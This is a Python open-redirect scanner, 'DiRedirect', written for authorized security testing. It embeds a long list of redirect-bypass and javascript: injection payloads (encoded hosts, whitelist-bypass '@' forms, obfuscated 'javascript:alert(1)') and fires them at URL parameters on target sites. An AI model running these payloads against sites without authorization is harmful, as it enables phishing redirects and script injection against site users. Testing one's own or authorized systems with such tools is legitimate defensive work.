#!/usr/bin/env python3
"""
DiRedirect - Open Redirect parameter tester
For authorized security testing only.

Examples:
  python DiRedirect.py -u "https://target.example/redirect?url=https://target.example/"
  python DiRedirect.py -l urls.txt
  python DiRedirect.py -u "https://target.example/page?next=/" --threads 5 --output results.txt
  python DiRedirect.py -u "https://target.example/" --discover
"""

from __future__ import annotations

import argparse
import concurrent.futures
import ipaddress
import re
import shutil
import subprocess
import sys
import time
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import (
    parse_qsl, urlencode, urljoin, urlsplit, urlunsplit, quote
)
from urllib.request import (
    Request,
    urlopen,
    HTTPRedirectHandler,
    HTTPHandler,
    HTTPSHandler,
    build_opener,
)

BANNER = r"""
  _____  _ _____          _ _          _
 |  __ \(_)  __ \        | (_)        | |
 | |  | |_| |__) |___  __| |_ _ __ ___| |_
 | |  | | |  _  // _ \/ _` | | '__/ __| __|
 | |__| | | | \ \  __/ (_| | | | | (__| |_
 |_____/|_|_|  \_\___|\__,_|_|_|  \___|\__|

 DiRedirect - Open Redirect tester | by diaa
"""

# Embedded from the supplied payloads.txt. You can also load a custom file
# with --payload-file. The scanner records Location headers and does not
# follow redirects, so payload destinations are not opened by this tool.
PAYLOADS_TEXT = r"""//google.com/%2f..
//www.whitelisteddomain.tld@google.com/%2f..
///google.com/%2f..
///www.whitelisteddomain.tld@google.com/%2f..
////google.com/%2f..
////www.whitelisteddomain.tld@google.com/%2f..
https://google.com/%2f..
https://www.whitelisteddomain.tld@google.com/%2f..
/https://google.com/%2f..
/https://www.whitelisteddomain.tld@google.com/%2f..
//www.google.com/%2f%2e%2e
//www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
///www.google.com/%2f%2e%2e
///www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
////www.google.com/%2f%2e%2e
////www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
https://www.google.com/%2f%2e%2e
https://www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
/https://www.google.com/%2f%2e%2e
/https://www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
//google.com/
//www.whitelisteddomain.tld@google.com/
///google.com/
///www.whitelisteddomain.tld@google.com/
////google.com/
////www.whitelisteddomain.tld@google.com/
https://google.com/
https://www.whitelisteddomain.tld@google.com/
/https://google.com/
/https://www.whitelisteddomain.tld@google.com/
//google.com//
//www.whitelisteddomain.tld@google.com//
///google.com//
///www.whitelisteddomain.tld@google.com//
////google.com//
////www.whitelisteddomain.tld@google.com//
https://google.com//
https://www.whitelisteddomain.tld@google.com//
//https://google.com//
//https://www.whitelisteddomain.tld@google.com//
//www.google.com/%2e%2e%2f
//www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
///www.google.com/%2e%2e%2f
///www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
////www.google.com/%2e%2e%2f
////www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
https://www.google.com/%2e%2e%2f
https://www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
//https://www.google.com/%2e%2e%2f
//https://www.whitelisteddomain.tld@www.google.com/%2e%2e%2f
///www.google.com/%2e%2e
///www.whitelisteddomain.tld@www.google.com/%2e%2e
////www.google.com/%2e%2e
////www.whitelisteddomain.tld@www.google.com/%2e%2e
https:///www.google.com/%2e%2e
https:///www.whitelisteddomain.tld@www.google.com/%2e%2e
//https:///www.google.com/%2e%2e
//www.whitelisteddomain.tld@https:///www.google.com/%2e%2e
/https://www.google.com/%2e%2e
/https://www.whitelisteddomain.tld@www.google.com/%2e%2e
///www.google.com/%2f%2e%2e
///www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
////www.google.com/%2f%2e%2e
////www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
https:///www.google.com/%2f%2e%2e
https:///www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
/https://www.google.com/%2f%2e%2e
/https://www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
/https:///www.google.com/%2f%2e%2e
/https:///www.whitelisteddomain.tld@www.google.com/%2f%2e%2e
/%09/google.com
/%09/www.whitelisteddomain.tld@google.com
//%09/google.com
//%09/www.whitelisteddomain.tld@google.com
///%09/google.com
///%09/www.whitelisteddomain.tld@google.com
////%09/google.com
////%09/www.whitelisteddomain.tld@google.com
https://%09/google.com
https://%09/www.whitelisteddomain.tld@google.com
/%5cgoogle.com
/%5cwww.whitelisteddomain.tld@google.com
//%5cgoogle.com
//%5cwww.whitelisteddomain.tld@google.com
///%5cgoogle.com
///%5cwww.whitelisteddomain.tld@google.com
////%5cgoogle.com
////%5cwww.whitelisteddomain.tld@google.com
https://%5cgoogle.com
https://%5cwww.whitelisteddomain.tld@google.com
/https://%5cgoogle.com
/https://%5cwww.whitelisteddomain.tld@google.com
https://google.com
https://www.whitelisteddomain.tld@google.com
javascript:alert(1);
javascript:alert(1)
//javascript:alert(1);
/javascript:alert(1);
//javascript:alert(1)
/javascript:alert(1)
/%5cjavascript:alert(1);
/%5cjavascript:alert(1)
//%5cjavascript:alert(1);
//%5cjavascript:alert(1)
/%09/javascript:alert(1);
/%09/javascript:alert(1)
java%0d%0ascript%0d%0a:alert(0)
//google.com
https:google.com
//google%E3%80%82com
\/\/google.com/
/\/google.com/
//google%00.com
https://www.whitelisteddomain.tld/https://www.google.com/
";alert(0);//
javascript://www.whitelisteddomain.tld?%a0alert%281%29
http://0xd8.0x3a.0xd6.0xce
http://www.whitelisteddomain.tld@0xd8.0x3a.0xd6.0xce
http://3H6k7lIAiqjfNeN@0xd8.0x3a.0xd6.0xce
http://XY>.7d8T\205pZM@0xd8.0x3a.0xd6.0xce
http://0xd83ad6ce
http://www.whitelisteddomain.tld@0xd83ad6ce
http://3H6k7lIAiqjfNeN@0xd83ad6ce
http://XY>.7d8T\205pZM@0xd83ad6ce
http://3627734734
http://www.whitelisteddomain.tld@3627734734
http://3H6k7lIAiqjfNeN@3627734734
http://XY>.7d8T\205pZM@3627734734
http://472.314.470.462
http://www.whitelisteddomain.tld@472.314.470.462
http://3H6k7lIAiqjfNeN@472.314.470.462
http://XY>.7d8T\205pZM@472.314.470.462
http://0330.072.0326.0316
http://www.whitelisteddomain.tld@0330.072.0326.0316
http://3H6k7lIAiqjfNeN@0330.072.0326.0316
http://XY>.7d8T\205pZM@0330.072.0326.0316
http://00330.00072.0000326.00000316
http://www.whitelisteddomain.tld@00330.00072.0000326.00000316
http://3H6k7lIAiqjfNeN@00330.00072.0000326.00000316
http://XY>.7d8T\205pZM@00330.00072.0000326.00000316
http://[::216.58.214.206]
http://www.whitelisteddomain.tld@[::216.58.214.206]
http://3H6k7lIAiqjfNeN@[::216.58.214.206]
http://XY>.7d8T\205pZM@[::216.58.214.206]
http://[::ffff:216.58.214.206]
http://www.whitelisteddomain.tld@[::ffff:216.58.214.206]
http://3H6k7lIAiqjfNeN@[::ffff:216.58.214.206]
http://XY>.7d8T\205pZM@[::ffff:216.58.214.206]
http://0xd8.072.54990
http://www.whitelisteddomain.tld@0xd8.072.54990
http://3H6k7lIAiqjfNeN@0xd8.072.54990
http://XY>.7d8T\205pZM@0xd8.072.54990
http://0xd8.3856078
http://www.whitelisteddomain.tld@0xd8.3856078
http://3H6k7lIAiqjfNeN@0xd8.3856078
http://XY>.7d8T\205pZM@0xd8.3856078
http://00330.3856078
http://www.whitelisteddomain.tld@00330.3856078
http://3H6k7lIAiqjfNeN@00330.3856078
http://XY>.7d8T\205pZM@00330.3856078
http://00330.0x3a.54990
http://www.whitelisteddomain.tld@00330.0x3a.54990
http://3H6k7lIAiqjfNeN@00330.0x3a.54990
http://XY>.7d8T\205pZM@00330.0x3a.54990
http:0xd8.0x3a.0xd6.0xce
http:www.whitelisteddomain.tld@0xd8.0x3a.0xd6.0xce
http:3H6k7lIAiqjfNeN@0xd8.0x3a.0xd6.0xce
http:XY>.7d8T\205pZM@0xd8.0x3a.0xd6.0xce
http:0xd83ad6ce
http:www.whitelisteddomain.tld@0xd83ad6ce
http:3H6k7lIAiqjfNeN@0xd83ad6ce
http:XY>.7d8T\205pZM@0xd83ad6ce
http:3627734734
http:www.whitelisteddomain.tld@3627734734
http:3H6k7lIAiqjfNeN@3627734734
http:XY>.7d8T\205pZM@3627734734
http:472.314.470.462
http:www.whitelisteddomain.tld@472.314.470.462
http:3H6k7lIAiqjfNeN@472.314.470.462
http:XY>.7d8T\205pZM@472.314.470.462
http:0330.072.0326.0316
http:www.whitelisteddomain.tld@0330.072.0326.0316
http:3H6k7lIAiqjfNeN@0330.072.0326.0316
http:XY>.7d8T\205pZM@0330.072.0326.0316
http:00330.00072.0000326.00000316
http:www.whitelisteddomain.tld@00330.00072.0000326.00000316
http:3H6k7lIAiqjfNeN@00330.00072.0000326.00000316
http:XY>.7d8T\205pZM@00330.00072.0000326.00000316
http:[::216.58.214.206]
http:www.whitelisteddomain.tld@[::216.58.214.206]
http:3H6k7lIAiqjfNeN@[::216.58.214.206]
http:XY>.7d8T\205pZM@[::216.58.214.206]
http:[::ffff:216.58.214.206]
http:www.whitelisteddomain.tld@[::ffff:216.58.214.206]
http:3H6k7lIAiqjfNeN@[::ffff:216.58.214.206]
http:XY>.7d8T\205pZM@[::ffff:216.58.214.206]
http:0xd8.072.54990
http:www.whitelisteddomain.tld@0xd8.072.54990
http:3H6k7lIAiqjfNeN@0xd8.072.54990
http:XY>.7d8T\205pZM@0xd8.072.54990
http:0xd8.3856078
http:www.whitelisteddomain.tld@0xd8.3856078
http:3H6k7lIAiqjfNeN@0xd8.3856078
http:XY>.7d8T\205pZM@0xd8.3856078
http:00330.3856078
http:www.whitelisteddomain.tld@00330.3856078
http:3H6k7lIAiqjfNeN@00330.3856078
http:XY>.7d8T\205pZM@00330.3856078
http:00330.0x3a.54990
http:www.whitelisteddomain.tld@00330.0x3a.54990
http:3H6k7lIAiqjfNeN@00330.0x3a.54990
http:XY>.7d8T\205pZM@00330.0x3a.54990
〱google.com
〵google.com
ゝgoogle.com
ーgoogle.com
ｰgoogle.com
/〱google.com
/〵google.com
/ゝgoogle.com
/ーgoogle.com
/ｰgoogle.com
%68%74%74%70%3a%2f%2f%67%6f%6f%67%6c%65%2e%63%6f%6d
http://%67%6f%6f%67%6c%65%2e%63%6f%6d
<>javascript:alert(1);
<>//google.com
//google.com\@www.whitelisteddomain.tld
https://:@google.com\@www.whitelisteddomain.tld
\x6A\x61\x76\x61\x73\x63\x72\x69\x70\x74\x3aalert(1)
\u006A\u0061\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074\u003aalert(1)
ja\nva\tscript\r:alert(1)
\j\av\a\s\cr\i\pt\:\a\l\ert\(1\)
\152\141\166\141\163\143\162\151\160\164\072alert(1)
http://google.com:80#@www.whitelisteddomain.tld/
http://google.com:80?@www.whitelisteddomain.tld/
http://google.com\www.whitelisteddomain.tld
http://google.com&www.whitelisteddomain.tld
http:///////////google.com
\\google.com
http://www.whitelisteddomain.tld.google.com
/%09/example.com
/%2f%2fexample.com
/%2f%5c%2f%67%6f%6f%67%6c%65%2e%63%6f%6d/
/%5cexample.com
/%68%74%74%70%3a%2f%2f%67%6f%6f%67%6c%65%2e%63%6f%6d
/.example.com
//%09/example.com
//%5cexample.com
///%09/example.com
///%5cexample.com
////%09/example.com
////%5cexample.com
/////example.com
/////example.com/
////\;@example.com
////example.com/
////example.com/%2e%2e
////example.com/%2e%2e%2f
////example.com/%2f%2e%2e
////example.com/%2f..
////example.com//
///\;@example.com
///example.com
///example.com/
///example.com/%2e%2e
///example.com/%2e%2e%2f
///example.com/%2f%2e%2e
///example.com/%2f..
///example.com//
//example.com
//example.com/
//example.com/%2e%2e
//example.com/%2e%2e%2f
//example.com/%2f%2e%2e
//example.com/%2f..
//example.com//
//google%00.com
//google%E3%80%82com
//https:///example.com/%2e%2e
//https://example.com/%2e%2e%2f
//https://example.com//
/<>//example.com
/?url=//example.com&next=//example.com&redirect=//example.com&redir=//example.com&rurl=//example.com&redirect_uri=//example.com
/?url=/\/example.com&next=/\/example.com&redirect=/\/example.com&redirect_uri=/\/example.com
/?url=Https://example.com&next=Https://example.com&redirect=Https://example.com&redir=Https://example.com&rurl=Https://example.com&redirect_uri=Https://example.com
/\/\/example.com/
/\/example.com/
/example.com/%2f%2e%2e
/http://%67%6f%6f%67%6c%65%2e%63%6f%6d
/http://example.com
/http:/example.com
/https:/%5cexample.com/
/https://%09/example.com
/https://%5cexample.com
/https:///example.com/%2e%2e
/https:///example.com/%2f%2e%2e
/https://example.com
/https://example.com/
/https://example.com/%2e%2e
/https://example.com/%2e%2e%2f
/https://example.com/%2f%2e%2e
/https://example.com/%2f..
/https://example.com//
/https:example.com
/redirect?url=//example.com&next=//example.com&redirect=//example.com&redir=//example.com&rurl=//example.com&redirect_uri=//example.com
/redirect?url=/\/example.com&next=/\/example.com&redirect=/\/example.com&redir=/\/example.com&rurl=/\/example.com&redirect_uri=/\/example.com
/redirect?url=Https://example.com&next=Https://example.com&redirect=Https://example.com&redir=Https://example.com&rurl=Https://example.com&redirect_uri=Https://example.com"""
PAYLOADS = list(dict.fromkeys(
    line.strip() for line in PAYLOADS_TEXT.splitlines()
    if line.strip() and not line.lstrip().startswith("#")
))

DEFAULT_PARAMS = [
    "url", "next", "redirect", "redirect_url", "redirect_uri", "return",
    "return_to", "returnUrl", "return_url", "continue", "dest", "destination",
    "target", "view", "to", "out", "link", "goto", "redir", "r", "rurl",
    "callback", "success"
]
USER_AGENT = "DiRedirect/1.0 (authorized security testing)"


def normalize_url(value: str) -> str:
    value = value.strip()
    if not value:
        raise ValueError("URL is empty")
    if "://" not in value:
        value = "https://" + value
    parts = urlsplit(value)
    if parts.scheme.lower() not in ("http", "https") or not parts.netloc:
        raise ValueError(f"Only valid HTTP/HTTPS URLs are supported: {value}")
    return value


def read_lines(path: str) -> list[str]:
    p = Path(path)
    if not p.is_file():
        raise ValueError(f"File not found: {path}")
    return [line.strip() for line in p.read_text(encoding="utf-8", errors="replace").splitlines()
            if line.strip() and not line.lstrip().startswith("#")]


def load_payloads(path: str | None) -> list[str]:
    if not path:
        return PAYLOADS
    values = read_lines(path)
    if not values:
        raise ValueError("Payload file contains no usable payloads")
    return list(dict.fromkeys(values))


def build_test_url(base_url: str, parameter: str, payload: str) -> str:
    parts = urlsplit(base_url)
    query = parse_qsl(parts.query, keep_blank_values=True)
    replaced = False
    new_query = []
    for key, value in query:
        if key == parameter:
            new_query.append((key, payload))
            replaced = True
        else:
            new_query.append((key, value))
    if not replaced:
        new_query.append((parameter, payload))
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/", urlencode(new_query), parts.fragment))


class NoRedirectHandler(HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def get_location(url: str, timeout: float) -> tuple[int | None, str | None, str | None]:
    req = Request(url, headers={"User-Agent": USER_AGENT, "Accept": "*/*"})
    opener = build_opener(NoRedirectHandler(), HTTPHandler(), HTTPSHandler())
    try:
        with opener.open(req, timeout=timeout) as response:
            return response.status, response.headers.get("Location"), None
    except HTTPError as exc:
        return exc.code, exc.headers.get("Location"), None
    except (URLError, TimeoutError, OSError, ValueError) as exc:
        return None, None, str(exc)


def is_external_redirect(target_url: str, location: str) -> tuple[bool, str]:
    """Return whether Location resolves to a different host or an active scheme."""
    try:
        base_host = (urlsplit(target_url).hostname or "").lower().rstrip(".")
        absolute = urljoin(target_url, location.strip())
        dest = urlsplit(absolute)
        scheme = dest.scheme.lower()
        if scheme in ("javascript", "data", "vbscript"):
            return True, f"non-HTTP redirect scheme: {scheme}"
        if scheme not in ("http", "https"):
            return False, "non-web Location"
        dest_host = (dest.hostname or "").lower().rstrip(".")
        if dest_host and base_host and dest_host != base_host:
            return True, f"external host: {dest_host}"
    except ValueError:
        pass
    return False, "same-origin or unresolved Location"


def test_one(base_url: str, parameter: str, payload: str, timeout: float):
    probe = build_test_url(base_url, parameter, payload)
    status, location, error = get_location(probe, timeout)
    if error:
        return None
    if not location or status is None or not (300 <= status < 400):
        return None
    vulnerable, reason = is_external_redirect(base_url, location)
    if vulnerable:
        return {
            "url": base_url,
            "parameter": parameter,
            "payload": payload,
            "status": status,
            "location": location,
            "reason": reason,
        }
    return None


def discover_with_arjun(url: str, timeout: float) -> list[str]:
    if not shutil.which("arjun"):
        print("[!] Arjun not found. Install it with: pip install arjun")
        return []
    print(f"[*] Running Arjun parameter discovery for {url}")
    try:
        result = subprocess.run(
            ["arjun", "-u", url, "-oJ", "-"],
            capture_output=True, text=True, timeout=max(timeout * 10, 60),
            check=False
        )
        # Arjun output formats vary by version. Parse parameter names conservatively.
        text_out = (result.stdout or "") + "\n" + (result.stderr or "")
        found = set(re.findall(r'["\']([A-Za-z_][A-Za-z0-9_-]{0,63})["\']\s*:', text_out))
        found.update(re.findall(r"Found\s+(\d+)\s+parameters?.*?:\s*(.*)", text_out, re.I))
        return sorted(found)
    except (subprocess.TimeoutExpired, OSError) as exc:
        print(f"[!] Arjun discovery failed: {exc}")
        return []


def scan_url(url: str, params: list[str], payloads: list[str], args) -> list[dict]:
    print(f"\n[*] Target: {url}")
    target_params = list(params)
    if args.discover:
        target_params = sorted(set(target_params + discover_with_arjun(url, args.timeout)))
    parts = urlsplit(url)
    existing = [key for key, _ in parse_qsl(parts.query, keep_blank_values=True)]
    target_params = list(dict.fromkeys(existing + target_params))
    print(f"[*] Testing {len(target_params)} parameter names with {len(payloads)} payloads")

    findings = []
    jobs = [(url, param, payload, args.timeout)
            for param in target_params for payload in payloads]
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [pool.submit(test_one, *job) for job in jobs]
        for future in concurrent.futures.as_completed(futures):
            try:
                result = future.result()
                if result:
                    findings.append(result)
                    print(f"[VULNERABLE] {result['parameter']} -> {result['location']} "
                          f"(HTTP {result['status']}; {result['reason']})")
            except Exception as exc:
                print(f"[!] Test error: {exc}")
    return findings


def print_menu() -> None:
    print(BANNER)
    print("=" * 58)
    print(" [1] Scan a single URL")
    print(" [2] Scan multiple URLs from a file")
    print(" [3] Discover parameters with Arjun, then scan one URL")
    print(" [4] Discover parameters with Arjun, then scan a URL file")
    print(" [5] Exit")
    print("=" * 58)


def prompt_nonempty(message: str) -> str:
    while True:
        value = input(message).strip()
        if value:
            return value
        print("[!] This value cannot be empty.")


def interactive_args(args):
    """Populate argparse values from an interactive terminal menu."""
    while True:
        print_menu()
        choice = input("DiRedirect > ").strip()

        if choice == "1":
            args.url = prompt_nonempty("[?] Target URL: ")
            args.list = None
            args.discover = False
            return args
        elif choice == "2":
            args.list = prompt_nonempty("[?] URLs file: ")
            args.url = None
            args.discover = False
            return args
        elif choice == "3":
            args.url = prompt_nonempty("[?] Target URL: ")
            args.list = None
            args.discover = True
            return args
        elif choice == "4":
            args.list = prompt_nonempty("[?] URLs file: ")
            args.url = None
            args.discover = True
            return args
        elif choice == "5":
            print("[*] Exiting DiRedirect.")
            return None
        else:
            print("[!] Invalid option. Choose 1-5.")


def main() -> int:
    parser = argparse.ArgumentParser(
        description=(
            "Test URL parameters for open redirects. Only scan systems you own "
            "or are explicitly authorized to test."
        )
    )
    source = parser.add_mutually_exclusive_group(required=False)
    source.add_argument(
        "-u", "--url",
        help='Single target URL, e.g. -u "https://example.test/?next=/"'
    )
    source.add_argument(
        "-l", "--list",
        help="File containing one target URL per line"
    )
    parser.add_argument("-p", "--params", help="Comma-separated parameter names to test")
    parser.add_argument(
        "--payload-file",
        help="Custom payload file (one payload per line); default: embedded payload set"
    )
    parser.add_argument("--threads", type=int, default=5, help="Concurrent requests (default: 5; max: 20)")
    parser.add_argument("--timeout", type=float, default=8.0, help="Request timeout in seconds (default: 8)")
    parser.add_argument("--delay", type=float, default=0.0, help="Pause between target URLs in seconds")
    parser.add_argument("--output", help="Write findings to a text file")
    parser.add_argument("--discover", action="store_true", help="Use Arjun to discover parameters (requires Arjun)")
    args = parser.parse_args()

    # No target arguments means launch the interactive terminal interface.
    if not args.url and not args.list:
        if not sys.stdin.isatty():
            parser.print_help()
            print("\n[!] Interactive mode requires a terminal. Use -u URL or -l FILE.")
            return 2
        args = interactive_args(args)
        if args is None:
            return 0

    if not 1 <= args.threads <= 20:
        parser.error("--threads must be between 1 and 20")
    if args.timeout <= 0 or args.delay < 0:
        parser.error("--timeout must be positive and --delay cannot be negative")

    try:
        if args.url:
            targets = [normalize_url(args.url)]
        else:
            targets = [normalize_url(line) for line in read_lines(args.list)]
        payloads = load_payloads(args.payload_file)
    except (ValueError, OSError) as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 2

    params = (
        [item.strip() for item in args.params.split(",") if item.strip()]
        if args.params else list(DEFAULT_PARAMS)
    )
    if not params:
        print("[!] No parameter names supplied.")
        return 2

    if not args.url and args.discover:
        print("[!] Arjun discovery is enabled for every URL in the list.")

    print("\n[!] Authorization required: scan only systems you own or have permission to test.")
    print(f"[*] Targets: {len(targets)} | Payloads: {len(payloads)} | Threads: {args.threads}")

    all_findings = []
    for index, target in enumerate(targets):
        all_findings.extend(scan_url(target, params, payloads, args))
        if args.delay and index < len(targets) - 1:
            time.sleep(args.delay)

    print(f"\n[*] Scan complete. Candidate findings: {len(all_findings)}")
    if all_findings:
        lines = [
            f"[CANDIDATE] {item['url']} | parameter={item['parameter']} | "
            f"HTTP {item['status']} | Location={item['location']} | {item['reason']}"
            for item in all_findings
        ]
        if args.output:
            Path(args.output).write_text("\n".join(lines) + "\n", encoding="utf-8")
            print(f"[*] Results saved to {args.output}")
        else:
            print("\n".join(lines))
        print("[!] Manually validate each candidate; redirects can be affected by proxies and URL parsing.")
    else:
        print("[*] No candidate external redirects were detected.")
        if args.output:
            Path(args.output).write_text("No candidate external redirects detected.\n", encoding="utf-8")
            print(f"[*] Results saved to {args.output}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
